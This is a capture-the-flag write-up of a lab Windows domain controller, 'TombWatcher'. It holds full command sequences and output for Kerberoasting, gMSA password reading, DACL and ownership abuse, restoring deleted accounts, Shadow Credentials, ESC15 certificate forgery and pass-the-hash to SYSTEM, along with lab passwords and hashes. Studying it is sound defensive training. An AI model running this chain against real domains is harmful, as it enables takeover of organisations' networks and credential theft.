# TombWatcher Writeup

## Machine Information

| Machine | TombWatcher |
|---|---|
| OS | Windows Server 2019 (Build 17763) |
| Difficulty | Medium |
| Target | 10.129.232.167 (`DC01.tombwatcher.htb`) |

> [!Note]
> This is a complete walkthrough of the machine, including the dead ends, wrong turns, and retries I hit along the way. enjoy... T-T

---

## Enumeration

### Initial Credentials and Port Scan

The engagement started with a set of assumed-breach credentials for the `henry` account.

```bash
export pw='H3nry_987TGV!'
export user="henry"
```

I scanned the domain controller with Nmap and got the standard Windows domain controller port set, including LDAP, Kerberos, SMB, WinRM, and ADWS.

```
PORT      STATE SERVICE
53/tcp    open  domain
80/tcp    open  http
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
5985/tcp  open  wsman
9389/tcp  open  adws
49666/tcp open  unknown
49695/tcp open  unknown
49696/tcp open  unknown
49697/tcp open  unknown
49716/tcp open  unknown
49722/tcp open  unknown
```

The LDAP certificate was issued by `CN=tombwatcher-CA-1`, which told me early on that AD CS was present. SMB signing was enabled and required, and the system clock was roughly four hours ahead of mine.

I validated the credentials over SMB and listed the available shares.

```bash
nxc smb $ip -u $user -p $pw
nxc smb $ip -u $user -p $pw --shares
```

```
SMB  10.129.232.167  445  DC01  [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:tombwatcher.htb) (signing:True) (SMBv1:False) (DC:True)
SMB  10.129.232.167  445  DC01  [+] tombwatcher.htb\henry:H3nry_987TGV!
SMB  10.129.232.167  445  DC01  [*] Enumerated shares
SMB  10.129.232.167  445  DC01  Share           Permissions     Type       Remark
SMB  10.129.232.167  445  DC01  -----           -------------   -------    ---------------
SMB  10.129.232.167  445  DC01  ADMIN$                          DISKTREE   Remote Admin
SMB  10.129.232.167  445  DC01  C$                              DISKTREE   Default share
SMB  10.129.232.167  445  DC01  IPC$            READ            IPC        Remote IPC
SMB  10.129.232.167  445  DC01  NETLOGON        READ            DISKTREE   Logon server share
SMB  10.129.232.167  445  DC01  SYSVOL          READ            DISKTREE   Logon server share
```

Nothing in the shares was directly useful. I checked the domain password policy and the default domain policy privileges next.

```bash
nxc smb $ip -u $user -p $pw -M gpp_privileges
nxc smb $ip -u $user -p $pw --pass-pol
nxc ldap $ip -u $user -p $pw --admin-count
```

The password policy was extremely weak. Minimum password length was 1, complexity was disabled, maximum password age was not set, and lockout threshold was effectively unlimited. The domain policy granted `SeBackupPrivilege` to Backup Operators and Server Operators, but I had no membership in either group.

I confirmed AD CS was reachable through the classic web enrollment endpoint and counted the privileged accounts.

```
ENUM_CA  10.129.232.167  445  DC01  [*] Active Directory Certificate Services Found.
ENUM_CA  10.129.232.167  445  DC01  http://10.129.232.167/certsrv/certfnsh.asp
LDAP     10.129.232.167  389  DC01  Administrator
LDAP     10.129.232.167  389  DC01  krbtgt
```

I brute-forced the RID space to get a user list, then filtered the user objects out of it.

```bash
nxc smb $ip -u $user -p $pw --rid-brute > rid.txt
grep '(SidTypeUser)' rid.txt | cut -d '\' -f2 | cut -d ' ' -f1 > valid_user.txt
```

```
Administrator
Guest
krbtgt
DC01$
Henry
Alfred
sam
john
ansible_dev$
```

### Kerberos Attempts and Clock Skew

I tried AS-REP roasting first, but no account had `UF_DONT_REQUIRE_PREAUTH` set, and the machine and service accounts were either revoked or unavailable.

```bash
GetNPUsers.py $domain/henry:$pw -request -usersfile valid_user.txt -dc-ip $ip
```

I then went for Kerberoasting. The first attempt failed with a clock skew error, which was expected given the four-hour offset reported by Nmap.

```bash
GetUserSPNs.py $domain/henry:$pw -request -usersfile valid_user.txt -dc-ip $ip -outputfile hash.txt
```

![Kerberoasting Clock Skew Failure](./images/kerberoasting_failed.png)

I synchronized the clock against the domain controller and reran it.

```bash
sudo ntpdate -u $ip
GetUserSPNs.py $domain/henry:$pw -request -usersfile valid_user.txt -dc-ip $ip -outputfile hash.txt
```

This produced service tickets for `krbtgt`, `DC01$`, and `ansible_dev$`. The first two were encrypted with AES and were not realistic to crack, and the gMSA ticket did not yield an offline password either. I set that path aside and moved to Active Directory relationship abuse.

### BloodHound and Writable Objects

I collected BloodHound data with bloodyAD and imported it to look for delegated edges.

```bash
bloodyad --host $ip -u $user -p $pw get bloodhound
```

The most interesting edges were `WriteSPN` from Henry to Alfred, `ForceChangePassword` from `ansible_dev$` to Sam, `GenericAll` from John to the `ADCS` organizational unit, and `WriteOwner` from Sam to John.

![Henry WriteSPN to Alfred](./images/write_spn.png)

A direct `get writable` query as Henry confirmed the first edge.

```bash
bloodyad --host $ip -u $user -p $pw get writable
```

```
distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=tombwatcher,DC=htb
permission: WRITE

distinguishedName: CN=Henry,CN=Users,DC=tombwatcher,DC=htb
permission: WRITE

distinguishedName: CN=Alfred,CN=Users,DC=tombwatcher,DC=htb
permission: WRITE

distinguishedName: DC=tombwatcher.htb,CN=MicrosoftDNS,DC=DomainDnsZones,DC=tombwatcher,DC=htb
permission: CREATE_CHILD

distinguishedName: DC=_msdcs.tombwatcher.htb,CN=MicrosoftDNS,DC=ForestDnsZones,DC=tombwatcher,DC=htb
permission: CREATE_CHILD
```

![Henry Writable Objects Including Alfred](./images/writable.png)

---

## Initial Foothold

### SPN Injection and Kerberoasting Alfred

Since Henry could write Alfred's attributes, I planted an arbitrary SPN on Alfred and requested a service ticket for it. This is the standard `WriteSPN` to Kerberoasting chain: the KDC encrypts the ticket with the target account's key, and the weak domain password policy made an offline crack realistic.

```bash
bloodyad --host $ip -u $user -p $pw set object 'alfred' servicePrincipalName -v 'wakamiya/spn'
bloodyad --host $ip -u $user -p $pw get object 'alfred' --attr distinguishedName,servicePrincipalName,userAccountControl
```

```
distinguishedName: CN=Alfred,CN=Users,DC=tombwatcher,DC=htb
servicePrincipalName: wakamiya/spn
userAccountControl: NORMAL_ACCOUNT; DONT_EXPIRE_PASSWORD
```

![Alfred SPN Injection Confirmed](./images/set_spn.png)

The ticket request needed the clock synced again, otherwise the KDC rejected it.

```bash
sudo ntpdate $ip
GetUserSPNs.py $domain/henry:$pw -request-user alfred -dc-ip $ip
```

```
ServicePrincipalName  Name    MemberOf  PasswordLastSet             LastLogon  Delegation
--------------------  ------  --------  --------------------------  ---------  ----------
wakamiya/spn          Alfred            2025-05-12 22:17:03.526670  <never>
```

I passed the resulting `$krb5tgs$23$*Alfred$...` ticket to Hashcat and recovered the password.

```bash
hashcat -m 13100 -a 0 hash.txt /opt/rockyou.txt
```

The cracked plaintext was `basketball`, and Alfred authenticated cleanly over SMB.

![Alfred Service Ticket Cracked to basketball](./images/kerberoasting_success.png)

```bash
nxc smb $ip -u alfred -p $hash --shares
```

```
SMB  10.129.232.167  445  DC01  [+] tombwatcher.htb\alfred:basketball
```

### gMSA Password and the Infrastructure Group

As Alfred, I re-ran the writable-object query and confirmed the `WRITE` right on his own account, plus the DNS `CREATE_CHILD` rights.

```bash
bloodyad --host $ip -u alfred -p $hash get writable
```

```
distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=tombwatcher,DC=htb
permission: WRITE

distinguishedName: CN=Alfred,CN=Users,DC=tombwatcher,DC=htb
permission: WRITE

distinguishedName: DC=tombwatcher.htb,CN=MicrosoftDNS,DC=DomainDnsZones,DC=tombwatcher,DC=htb
permission: CREATE_CHILD

distinguishedName: DC=_msdcs.tombwatcher.htb,CN=MicrosoftDNS,DC=ForestDnsZones,DC=tombwatcher,DC=htb
permission: CREATE_CHILD
```

![Alfred Writable Objects](./images/alfred_writeself.png)

I checked the machine account quota and constrained delegation, then spidered the readable shares, but the GPP password module found nothing and this branch ended as a dead end.

```bash
nxc ldap $ip -u alfred -p $hash -M maq
nxc smb $ip -u alfred -p $hash -M spider_plus -o DOWNLOAD_FLAG=True
nxc smb $ip -u alfred -p $hash -M gpp_password
```

The interesting lead was a gMSA named `ansible_dev$`. Initial access to its managed password was denied because the `PrincipalsAllowedToReadPassword` attribute pointed at a group called `Infrastructure`.

```bash
nxc ldap $ip -u alfred -p $hash --gmsa
```

```
LDAP  10.129.232.167  389  DC01  [*] Getting GMSA Passwords
LDAP  10.129.232.167  389  DC01  Account: ansible_dev$  NTLM: <no read permissions>  PrincipalsAllowedToReadPassword: Infrastructure
```

![gMSA Password Initially Unreadable](./images/gMSA_read.png)

Since Alfred could write to his own group membership, I added him to `Infrastructure`. The lowercase name failed with an attribute-type error using uppercase (INFRASTRUCTURE) group names worked.

```bash
bloodyad --host $ip -u alfred -p $hash add groupMember INFRASTRUCTURE 'alfred'
bloodyad --host $ip -u alfred -p $hash get membership 'alfred'
```

![Alfred Added to Infrastructure](./images/infra_grup_join.png)

```
distinguishedName: CN=Infrastructure,CN=Users,DC=tombwatcher,DC=htb
objectSid: S-1-5-21-1392491010-1358638721-2126982587-1107
sAMAccountName: Infrastructure
```

The BloodHound edge from `ansible_dev$` to `sam` with `ForceChangePassword` was the next link.

![Ansible gMSA ForceChangePassword to Sam](./images/ansible_force.png)

After the group membership took effect, the gMSA password became readable.

```bash
nxc ldap $ip -u alfred -p $hash --gmsa
nxc ldap $ip -u alfred -p $hash --groups | grep -i 'infrastructure'
```

```
LDAP  10.129.232.167  389  DC01  Account: ansible_dev$  NTLM: 46b5ec453966c07abaf79136529ce69c  PrincipalsAllowedToReadPassword: Infrastructure
LDAP  10.129.232.167  389  DC01  Account: ansible_dev$  aes128-cts-hmac-sha1-96: e434e260caefcba56c02371142975d75
LDAP  10.129.232.167  389  DC01  Account: ansible_dev$  aes256-cts-hmac-sha1-96: 1b49bb5e84ab85f1c6b9d25b58c4651fb0fcfd304997a4d5971374c784e90c8a
LDAP  10.129.232.167  389  DC01  Infrastructure  1
```

![gMSA Password Read After Group Membership](./images/infra_grup_join_success.png)

I used the gMSA hash to reset Sam's password.

```bash
bloodyad --host $ip -u ansible_dev$ -p :46b5ec453966c07abaf79136529ce69c set password 'sam' 'Password123@'
nxc smb $ip -u sam -p 'Password123@'
```

```
SMB  10.129.232.167  445  DC01  [+] tombwatcher.htb\sam:Password123@
```

### From Sam to John and WinRM

A BloodHound `WriteOwner` edge from Sam to John meant Sam could take ownership of John's account and grant himself full control over it.

![Sam WriteOwner to John](./images/sam_writeowner.png)

```bash
bloodyad --host $ip -u sam -p 'Password123@' set owner john sam
dacledit.py $domain/sam:'Password123@' -dc-ip $ip -target 'john' -dc-host DC01.tombwatcher.htb -action 'write' -rights 'FullControl' -principal 'sam'
bloodyad --host $ip -u sam -p 'Password123@' set password 'john' 'Password123@'
```

```
[*] DACL backed up to dacledit-20261216-214512.bak
[*] DACL modified successfully!
[+] Password changed successfully!
```

![DACL Modification and Password Reset](./images/dacledit.png)

An earlier attempt to change John's password was rejected by the domain minimum-password-age policy, so I reset the machine and verified the reset through LDAP authentication rather than assuming it had applied.

John's credentials worked over WinRM, and I got a shell and the user flag.

```bash
nxc winrm $ip -u john -p 'Password123@'
evil-winrm-py -i $ip -u john -p 'Password123@'
```

```
WINRM  10.129.232.167  5985  DC01  [+] tombwatcher.htb\john:Password123@ (Pwn3d!)
```

```
evil-winrm-py PS C:\Users\john\Documents> type ../Desktop\user.txt
f4c8a05756dbf61085d4aa4594a76bcf
```

![WinRM Shell and User Flag](./images/user.png)

---

## Privilege Escalation

### AD CS Recon and an Unresolvable SID

From John's session I ran Certipy against the CA. The CA configuration showed web enrollment disabled, `User Specified SAN` disabled, `Request Disposition: Issue`, and only administrative groups with `ManageCa` and `ManageCertificates`.

```bash
certipy find -u john -p 'Password123@' -dc-ip $ip -target-ip $ip
```

Certipy found 33 templates, 11 enabled ones, and one CA, but it could not resolve a SID referenced in the template ACLs.

```
[!] Failed to lookup object with SID 'S-1-5-21-1392491010-1358638721-2126982587-1111'
```

![Certipy Unresolved SID 1111](./images/certipy_sid.png)

That unresolved SID was the key clue. I checked John's writable objects from Linux and from the WinRM session.

```bash
bloodyad --host $ip -u john -p 'Password123@' get writable
```

```
distinguishedName: CN=Deleted Objects,DC=tombwatcher,DC=htb
permission: WRITE

distinguishedName: OU=ADCS,DC=tombwatcher,DC=htb
permission: CREATE_CHILD; WRITE
OWNER: WRITE
DACL: WRITE

distinguishedName: CN=cert_admin\0ADEL:f80369c8-96a2-4a7f-a56c-9c15edd7d1e3,CN=Deleted Objects,DC=tombwatcher,DC=htb
permission: CREATE_CHILD; WRITE
OWNER: WRITE
DACL: WRITE

distinguishedName: CN=cert_admin\0ADEL:c1f1f0fe-df9c-494c-bf05-0679e181b358,CN=Deleted Objects,DC=tombwatcher,DC=htb
permission: CREATE_CHILD; WRITE
OWNER: WRITE
DACL: WRITE

distinguishedName: CN=cert_admin\0ADEL:938182c3-bf0b-410a-9aaa-45c8e1a02ebf,CN=Deleted Objects,DC=tombwatcher,DC=htb
permission: CREATE_CHILD; WRITE
OWNER: WRITE
DACL: WRITE
```

![John GenericAll Over ADCS](./images/john_generic_all.png)

![Three Deleted cert_admin Tombstones](./images/cert_admin.png)

BloodHound confirmed that John had `GenericAll` over the `ADCS` organizational unit. John could write to the Deleted Objects container, so I could restore a tombstoned account from there.

### Restoring the Wrong Tombstone First

I restored the `c1f1f0fe` tombstone and reset its password.

```bash
bloodyad --host $ip -u john -p 'Password123@' set restore 'CN=cert_admin\0ADEL:c1f1f0fe-df9c-494c-bf05-0679e181b358,CN=Deleted Objects,DC=tombwatcher,DC=htb'
bloodyad --host $ip -u john -p 'Password123@' set password 'cert_admin' 'Password123@'
```

Running Certipy as this account still produced no ESC15 finding, and the SID `...-1111` remained unresolved. Reading the account attributes explained why.

```bash
certipy account -u john@tombwatcher.htb -p 'Password123@' -dc-ip $ip -user cert_admin read
```

```
cn                    : cert_admin
distinguishedName     : CN=cert_admin,OU=ADCS,DC=tombwatcher,DC=htb
objectSid             : S-1-5-21-1392491010-1358638721-2126982587-1110
sAMAccountName        : cert_admin
userAccountControl    : 66048
```

This restored account had RID `1110`, while the template ACL referenced RID `1111`. A Shadow Credential attack against it returned the hash `cc8147f790c91200a3e02c2ebc65f9fb`, which belonged to the wrong account and did not unlock the template.

### Finding and Restoring the Right cert_admin

I listed deleted objects from the WinRM session and found three tombstoned `cert_admin` accounts.

```powershell
Get-ADObject -Filter 'isDeleted -eq $true' -IncludeDeletedObjects
```

```
Deleted           : True
DistinguishedName : CN=cert_admin\0ADEL:f80369c8-96a2-4a7f-a56c-9c15edd7d1e3,CN=Deleted Objects,DC=tombwatcher,DC=htb
ObjectGUID        : f80369c8-96a2-4a7f-a56c-9c15edd7d1e3

Deleted           : True
DistinguishedName : CN=cert_admin\0ADEL:c1f1f0fe-df9c-494c-bf05-0679e181b358,CN=Deleted Objects,DC=tombwatcher,DC=htb
ObjectGUID        : c1f1f0fe-df9c-494c-bf05-0679e181b358

Deleted           : True
DistinguishedName : CN=cert_admin\0ADEL:938182c3-bf0b-410a-9aaa-45c8e1a02ebf,CN=Deleted Objects,DC=tombwatcher,DC=htb
ObjectGUID        : 938182c3-bf0b-410a-9aaa-45c8e1a02ebf
```

![Three Deleted cert_admin Accounts](./images/three_admin.png)

The remaining `938182c3` tombstone was the one that matched the unresolved SID. I restored it with native PowerShell and verified its distinguished name.

```powershell
Restore-ADObject -Identity 938182c3-bf0b-410a-9aaa-45c8e1a02ebf
Get-ADObject -Filter 'ObjectGUID -eq "938182c3-bf0b-410a-9aaa-45c8e1a02ebf"' -SearchBase 'DC=TombWatcher,DC=HTB'
```

```
DistinguishedName                           Name       ObjectClass ObjectGUID
-----------------                           ----       ----------- ----------
CN=cert_admin,OU=ADCS,DC=tombwatcher,DC=htb cert_admin user        938182c3-bf0b-410a-9aaa-45c8e1a02ebf
```

![Restored cert_admin Object Verified](./images/Get-ADObject.png)

Since John had write access to that account, I used Shadow Credentials to recover its NT hash.

```bash
sudo ntpdate -u $ip && certipy shadow auto -u john -p 'Password123@' -dc-ip $ip -account cert_admin
```

```
[*] Key Credential generated with DeviceID '6b9d12f51b2f4947aa8461702cfa92b5'
[*] Successfully added Key Credential with device ID '6b9d12f51b2f4947aa8461702cfa92b5' to the Key Credentials for 'cert_admin'
[*] Trying to get TGT...
[*] Got TGT
[*] Trying to retrieve NT hash for 'cert_admin'
[*] Restoring the old Key Credentials for 'cert_admin'
[*] NT hash for 'cert_admin': f87ebf0febd9c4095c68a88928755773
```

![Shadow Credentials Hash for the Correct cert_admin](./images/1111_cert_admin.png)

### ESC15 on the WebServer Template

With that hash, Certipy finally correlated SID `...-1111` with `TOMBWATCHER.HTB\cert_admin` and flagged the template.

```bash
certipy find -u cert_admin -hashes :f87ebf0febd9c4095c68a88928755773 -dc-ip $ip -vulnerable
```

```
Certificate Templates
  0
    Template Name                       : WebServer
    Display Name                        : Web Server
    Certificate Authorities             : tombwatcher-CA-1
    Enabled                             : True
    Client Authentication               : False
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Extended Key Usage                  : Server Authentication
    Requires Manager Approval           : False
    Authorized Signatures Required      : 0
    Schema Version                      : 1
    Permissions
      Enrollment Permissions
        Enrollment Rights               : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
                                          TOMBWATCHER.HTB\cert_admin
      Write Property Enroll             : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
                                          TOMBWATCHER.HTB\cert_admin
    [+] User Enrollable Principals      : TOMBWATCHER.HTB\cert_admin
    [!] Vulnerabilities
      ESC15                             : Enrollee supplies subject and schema version is 1.
      ESC17                             : Enrollee supplies subject and template allows server authentication.
    [*] Remarks
      ESC15                             : Only applicable if the environment has not been patched. See CVE-2024-49019 or the wiki for more details.
      ESC17                             : Other prerequisites may be required for this to be exploitable. See the wiki for more details.
```

![WebServer Template ESC15 and ESC17](./images/ESC15.png)

ESC15, also known as EKUwu and tracked as CVE-2024-49019, affects unpatched certificate authorities. A schema version 1 template with `Enrollee Supplies Subject` enabled lets an enrollee submit an `Application Policies` extension inside the CSR, and the vulnerable CA copies that extension into the issued certificate without validating it against the template's real EKUs. Here the template only grants `Server Authentication`, so I injected the `Client Authentication` application policy to make the resulting certificate usable for client authentication. Because the template also allows a supplied subject, I could place Administrator's UPN and SID into the SAN and the SID security extension.

I pulled the Administrator SID first.

```bash
bloodyad --host $ip -u john -p 'Password123@' get object 'Administrator'
```

```
name: Administrator
objectSid: S-1-5-21-1392491010-1358638721-2126982587-500
sAMAccountName: Administrator
userAccountControl: NORMAL_ACCOUNT; DONT_EXPIRE_PASSWORD
```

Then I requested the certificate as `cert_admin`.

```bash
certipy req -u cert_admin@tombwatcher.htb -hashes :f87ebf0febd9c4095c68a88928755773 \
  -template WebServer -target DC01.tombwatcher.htb -ca tombwatcher-CA-1 \
  -upn Administrator@tombwatcher.htb \
  -sid 'S-1-5-21-1392491010-1358638721-2126982587-500' \
  -dc-ip $ip -application-policies 'Client Authentication'
```

```
[*] Requesting certificate via RPC
[*] Request ID is 10
[*] Successfully requested certificate
[*] Got certificate with UPN 'Administrator@tombwatcher.htb'
[*] Certificate object SID is 'S-1-5-21-1392491010-1358638721-2126982587-500'
[*] Saving certificate and private key to 'administrator.pfx'
```

I first tried the standard PKINIT authentication with the new certificate and it failed.

```bash
certipy auth -pfx administrator.pfx -dc-ip $ip
```

```
[*] Certificate identities:
[*]     SAN UPN: 'Administrator@tombwatcher.htb'
[*]     SAN URL SID: 'S-1-5-21-1392491010-1358638721-2126982587-500'
[*]     Security Extension SID: 'S-1-5-21-1392491010-1358638721-2126982587-500'
[*] Using principal: 'administrator@tombwatcher.htb'
[*] Trying to get TGT...
[-] Certificate is not valid for client authentication
[-] Check the certificate template and ensure it has the correct EKU(s)
[-] If you recently changed the certificate template, wait a few minutes for the change to propagate
[-] See the wiki for more information
```

The distinction between the two certificate extensions explains this failure. The `Extended Key Usage` extension still says `Server Authentication` because that comes from the template itself. The injected `Client Authentication` lands in the Microsoft `Application Policies` extension instead. Kerberos PKINIT validates the EKU extension, so this certificate is not directly usable for a PKINIT logon, but Schannel validates the application policies and accepts it. I therefore authenticated with the LDAPS shell option.

```bash
certipy auth -pfx administrator.pfx -dc-ip $ip -ldap-shell
```

```
[*] Certificate identities:
[*]     SAN UPN: 'Administrator@tombwatcher.htb'
[*]     SAN URL SID: 'S-1-5-21-1392491010-1358638721-2126982587-500'
[*]     Security Extension SID: 'S-1-5-21-1392491010-1358638721-2126982587-500'
[*] Connecting to 'ldaps://10.129.232.167:636'
[*] Authenticated to '10.129.232.167' as: 'u:TOMBWATCHER\\Administrator'
```

![ESC15 Certificate Request and LDAPS Shell as Administrator](./images/ldapshell.png)

### Shadow Credentials From the LDAPS Shell

The LDAPS shell gave me directory-level access as Administrator, so I planted a Shadow Credential on the Administrator account itself.

```
# set_shadow_creds Administrator
Found Target DN: CN=Administrator,CN=Users,DC=tombwatcher,DC=htb
Target SID: S-1-5-21-1392491010-1358638721-2126982587-500

KeyCredential generated with DeviceID: c9eb5752-bb93-4c9d-a5c7-714b8a6bb4a4
Shadow credentials successfully added!
Saved PFX (#PKCS12) certificate & key at path: uzyQwkmJ.pfx
Must be used with password: 3KEwDQVbEyxAMhoremfi
```

![Shadow Credential Planted on Administrator](./images/shadowcreds_admin.png)

Authenticating with that generated certificate returned a TGT and the Administrator NT hash.

```bash
certipy auth -pfx uzyQwkmJ.pfx -username Administrator -domain tombwatcher.htb \
  -password '3KEwDQVbEyxAMhoremfi' -dc-ip $ip
```

```
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@tombwatcher.htb': aad3b435b51404eeaad3b435b51404ee:f61db423bebe3328d33af26741afe5fc
```

![Administrator NT Hash From Shadow Credentials](./images/NTHASH_admin.png)

---

## Root

I passed the hash to `psexec.py` and got a SYSTEM shell.

```bash
psexec.py tombwatcher.htb/Administrator@tombwatcher.htb -hashes :f61db423bebe3328d33af26741afe5fc -dc-ip $ip
```

```
[*] Requesting shares on tombwatcher.htb.....
[*] Found writable share ADMIN$
[*] Uploading file StoEuwcA.exe
[*] Opening SVCManager on tombwatcher.htb.....
[*] Creating service zSxi on tombwatcher.htb.....
[*] Starting service zSxi.....
[!] Press help for extra shell commands

C:\Windows\system32> whoami
nt authority\system

C:\Windows\system32> type C:\Users\Administrator\Desktop\root.txt
362e76f3858576007d9cea82d6e66310
```

![SYSTEM Shell and Root Flag](./images/root.png)

---

## Lessons Learned

**Weak domain password policy turns any SPN write into a foothold.** A single `WriteSPN` edge on Alfred was enough to request an offline ticket and crack `basketball` almost instantly, because complexity and lockout controls were effectively absent.

**Group membership is part of the secret when dealing with gMSAs.** The gMSA password was unreadable until Alfred was added to `Infrastructure`, so the `PrincipalsAllowedToReadPassword` attribute is the real gate, not the gMSA object itself.

**Object ownership is a privilege escalation primitive on its own.** Sam's `WriteOwner` over John meant I could take ownership, rewrite the DACL, and reset John's password without ever knowing it.

**Deleted objects keep their SIDs and their ACL entries.** The unresolved SID `...-1111` in the template ACL was the whole ESC15 path. Restoring the wrong `cert_admin` tombstone gave me RID `1110`, which looked correct but granted nothing, and only the `938182c3` tombstone matched the ACE.

**ESC15 exploits the gap between EKU and Application Policies.** Injecting `Client Authentication` into a `Server Authentication` V1 template produces a certificate that Schannel accepts over LDAPS but Kerberos PKINIT rejects, because the two stacks read different extensions. Using `-ldap-shell` is the correct way to consume that certificate.

**An LDAPS shell is a privileged position, not a final goal.** From the authenticated Administrator LDAP session, planting a Shadow Credential converted the Schannel-only access into a TGT and NT hash that worked for pass-the-hash and `psexec.py`.

---

## Tools & References

| Tool | Purpose |
|---|---|
| **nmap** | Port and service enumeration |
| **NetExec (`nxc`)** | SMB/LDAP validation, shares, policies, user enumeration, gMSA secrets, misc modules |
| **bloodyAD** | LDAP object queries, group membership changes, DACL/ownership edits, tombstone restore |
| **BloodHound CE** | Graph analysis of delegated AD edges |
| **Impacket (`GetNPUsers.py`, `GetUserSPNs.py`, `psexec.py`)** | Kerberoasting, AS-REP checks, pass-the-hash code execution |
| **hashcat** | Offline cracking of the recovered service ticket |
| **certipy-ad** | AD CS enumeration, Shadow Credentials, certificate enrollment, PKINIT and LDAPS authentication |
| **ntpdate** | Kerberos clock synchronization with the DC |
| **evil-winrm-py** | Interactive WinRM shell |
| **PowerShell (`Get-ADObject`, `Restore-ADObject`)** | Listing and restoring deleted AD objects from the WinRM session |

**References:**

- [Certipy Privilege Escalation Wiki - ESC15](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [Certipy GitHub Repository](https://github.com/ly4k/Certipy)
- [NetExec GitHub Repository](https://github.com/Pennyw0rth/NetExec)
- [Impacket GitHub Repository](https://github.com/fortra/impacket)
- [CVE-2024-49019 Detail](https://nvd.nist.gov/vuln/detail/CVE-2024-49019)
